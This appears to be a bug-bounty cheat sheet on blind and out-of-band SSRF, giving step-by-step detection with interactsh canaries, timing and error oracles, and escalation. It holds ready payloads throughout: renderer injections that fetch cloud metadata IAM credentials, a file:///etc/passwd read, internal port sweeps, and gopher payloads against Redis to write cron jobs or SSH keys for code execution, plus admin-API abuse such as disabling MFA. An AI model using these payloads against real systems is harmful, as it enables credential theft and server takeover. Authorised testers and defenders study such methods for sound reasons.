# Blind & Out-of-Band SSRF — Detection and Escalation

Blind SSRF returns no body. Your job: (1) prove it's server-side, (2) extract *some* oracle, (3) escalate
to full-read or an internal-service impact. Blind-only to a non-sensitive host is low value — always push.

---

## STEP 1 — DETECT (Collaborator / interactsh, per-param unique subdomain)

```bash
interactsh-client -v        # → UNIQUE.oast.fun  (mint a fresh sub per param: p1., p2., ...)
# or Burp Collaborator: click "Copy to clipboard" per test
```

Fire one unique canary per candidate so the log tells you exactly which param is live:
```
param url=          → http://p1.UNIQUE.oast.fun/
param image_url=    → http://p2.UNIQUE.oast.fun/a.png
webhook=            → http://p3.UNIQUE.oast.fun/
renderer body       → <img src="http://p4.UNIQUE.oast.fun/x">
redirect/next=      → //p5.UNIQUE.oast.fun
```

**Confirm SERVER-SIDE (the false-positive gate):**
```
✅ DNS + HTTP from the TARGET egress / cloud IP; server-side UA:
     Go-http-client, python-requests, Java/1.x, okhttp, libwww-perl, curl, Apache-HttpClient,
     wkhtmltopdf, HeadlessChrome, node-fetch, axios, Ruby, PHP/cURL
❌ Hit from YOUR browser IP / your UA  → client-side fetch, NOT SSRF.
```
A **DNS-only** hit (no HTTP) usually means a resolver/validation pinger — note it but it rarely pays; try to
provoke an actual connection (different scheme/port) or move to an oracle below.

---

## STEP 2 — EXTRACT AN ORACLE (turn blind → semi-blind)

When no body comes back, measure differences:

### Response-status / length / error oracle
```
Reachable internal host  → 200 / specific length / "connected"
Closed port              → connection-refused error / different length / faster
Filtered                 → timeout (slow)
```
Probe internal ranges and well-known ports to map what's alive:
```
http://127.0.0.1:6379/    (Redis)        http://127.0.0.1:9200/  (Elasticsearch)
http://127.0.0.1:8080/    (app/actuator) http://127.0.0.1:5984/  (CouchDB)
http://127.0.0.1:2379/    (etcd)         http://127.0.0.1:8500/  (Consul)
http://169.254.169.254/   (metadata)     http://127.0.0.1:15672/ (RabbitMQ mgmt)
http://10.0.0.1/ ... sweep /16 via length/timing diffs
```

### Timing oracle
```
Internal-reachable host        → fast, consistent
Unrouteable / firewalled host  → hangs to timeout
=> binary-search the internal range by timing. Re-test 3× to rule out jitter.
```

### Error-message oracle
A returned error often leaks the fetched response:
```
"Invalid image: <html>...internal page...</html>"     # image proxy leaks the body in the error
"Unsupported content-type: text/html; got: <title>Admin</title>"
"Connection refused to 10.1.2.3:8080"                  # confirms internal IP + port state
```

---

## STEP 3 — ESCALATE BLIND → FULL-READ

Levers, in order of payoff:

1. **Renderer features** (PDF / HTML-to-image / screenshot): the fetched response is *embedded* in the
   output you download. Inject into the rendered HTML:
   ```html
   <img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
   <iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
   <script>fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/').then(r=>r.text()).then(t=>document.write(t))</script>
   <link rel="stylesheet" href="http://127.0.0.1:8080/admin">
   <object data="file:///etc/passwd"></object>
   ```
   Headless-Chrome renderers will execute the `fetch` and paint the result → full-read in the PDF/PNG.
   (DoD PDF generator $1628209; Evernote $1189367.)

2. **Import features** ("import from URL", "import as docs"): the fetched body *becomes* the imported
   document you can then open/export → full-read. (Dropbox $17.5k, Lark $5k, GitLab import $10k.)

3. **Image proxy / resize**: request a non-image internal URL; many leak the raw body or echo it in an error.

4. **oembed / unfurl / link-preview**: the preview card may echo `<title>`, `<meta>`, or a snippet of the
   internal page → partial read. (Reddit matrix preview $6k.)

5. **SVG / XXE bridge**: if the renderer parses SVG/XML, `<image xlink:href="...">` or XXE `SYSTEM` can pull
   internal/`file://` content (XXE→SSRF→full-read). See protocol-smuggling.md for `file://`.

---

## STEP 4 — BLIND-ONLY IMPACT (when full-read truly isn't possible)

A blind SSRF can still be Critical if it reaches a mutating internal service:
```
gopher://127.0.0.1:6379/_...     → Redis: write cron / SSH key → RCE          (Shopify Exchange → ROOT)
gopher://127.0.0.1:11211/_...    → Memcached: poison cache
http://127.0.0.1:8500/v1/...     → Consul/etcd: register service / read KV (secrets)
internal webhook to admin API    → state change (deactivate MFA, grant admin)
```
See `references/protocol-smuggling.md` for gopher payload construction.

---

## INTERACTSH / COLLABORATOR TIPS

- **One subdomain per param** = attribution. Don't reuse the same canary across params.
- Log both **DNS** and **HTTP** events; DNS-only vs DNS+HTTP tells you validation-vs-fetch.
- Capture the **source IP** and **User-Agent** of the HTTP hit — that's your server-side proof for the report.
- Use a unique **path** too (`/p1-<random>`) so you can prove the body you later see came from *your* canary
  (full-read confirmation), not from cache or reflection.
- For renderers, embed the canary in the rendered body and confirm the hit fires when you generate the PDF.
